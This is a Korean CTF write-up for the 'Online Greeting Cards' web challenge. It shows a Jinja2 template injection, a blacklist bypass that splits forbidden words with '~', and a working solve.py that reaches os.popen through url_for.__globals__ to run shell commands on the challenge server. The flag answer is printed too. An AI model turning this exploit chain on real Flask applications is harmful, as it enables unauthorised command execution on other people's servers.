---
{"title":"Online Greeting Cards","date":"2026-11-28","category":"ctf","section":["나이츠 프론티어에서 팀을 모아 온라인 CTF 참여하기"],"tags":["N0v4CTF 2026","나이츠 프론티어","web"],"summary":"N0v4 CTF 2026 web 문제 풀이."}
---

# Online Greeting Cards

[대회 후기](/posts/2026-11-29-knights-frontier-online-ctf.html)

## 문제와 첫 단서

축하 카드의 이름에 `{{7*7}}`을 넣으면 미리보기에 `Greeting card for 49`가 출력된다.

## 풀이 원리

사용자가 입력한 이름이 `render_template_string`으로 실행되는 SSTI다.

서버에서 읽어 낸 원본 `/app/app.py`의 22–24행은 입력을 소문자로 바꾼 뒤 금지어가 **연속된 글자**로 들어 있는지만 검사한다. 32–50행은 검사를 통과한 `name`을 템플릿 문자열에 넣고 `render_template_string`으로 실행한다.

```python
def is_safe(payload: str) -> bool:
    lowered = payload.lower()
    return not any(bad in lowered for bad in BLACKLIST)

template = f"""<h2>Greeting card for {name}</h2> ..."""
rendered = render_template_string(template)
```

실제로 `{{config}}`는 `Forbidden keyword detected!`가 되지만, `{{"con" ~ "fig"}}`는 `config`를 출력했다. `~`는 템플릿 안에서 글자를 이어 붙이는 연산이다. 검사는 합치기 **전**의 원문을 보고, 템플릿은 합친 **후**의 단어를 사용한다.

`url_for` 함수는 템플릿에서 사용할 수 있었다. 이 함수의 `__globals__` 사전에서 이미 로드된 `os` 모듈을 찾았다. `os.popen`은 서버에서 명령을 실행하고 그 출력을 돌려준다. `globals`, `os`, `popen`, `read`라는 금지어를 각각 나누어 조립했다. `url_for[키]` 형태는 Jinja가 속성 접근도 시도하므로 함수의 `__globals__`에 닿는다.

먼저 `ls /`를 실행하자 `/sec_d52e01d6.txt`가 보였다. 그 파일을 `cat`으로 읽어 플래그를 얻었다.

## 재현 코드

### solve.py

```python
import html
import re
import requests

TARGET = "http://103.153.74.191:8003/preview"
GADGET = 'url_for["__glo" ~ "bals__"]["o" ~ "s"]["po" ~ "pen"]'

def run(command: str) -> str:
    payload = '{{' + GADGET + '(' + repr(command) + ')["re" ~ "ad"]()}}'
    response = requests.post(TARGET, data={"name": payload, "message": "Hi"}, timeout=10)
    response.raise_for_status()
    match = re.search(r"Greeting card for (.*?)</h2>", response.text, re.S)
    if not match:
        raise RuntimeError("템플릿 결과가 보이지 않습니다")
    return html.unescape(match.group(1)).strip()

listing = run("ls /")
secret_file = re.search(r"\b(sec_[a-f0-9]+\.txt)\b", listing).group(1)
flag = run("cat /" + secret_file)
assert re.fullmatch(r"NVR\{[^}]+\}", flag)
print("secret file:", "/" + secret_file)
print(flag)
```

## 결과

```text
secret file: /sec_d52e01d6.txt
NVR{ssti_bl4ckl1st_byp4ss_v14_attr_filter}
```

## 플래그

```text
NVR{ssti_bl4ckl1st_byp4ss_v14_attr_filter}
```
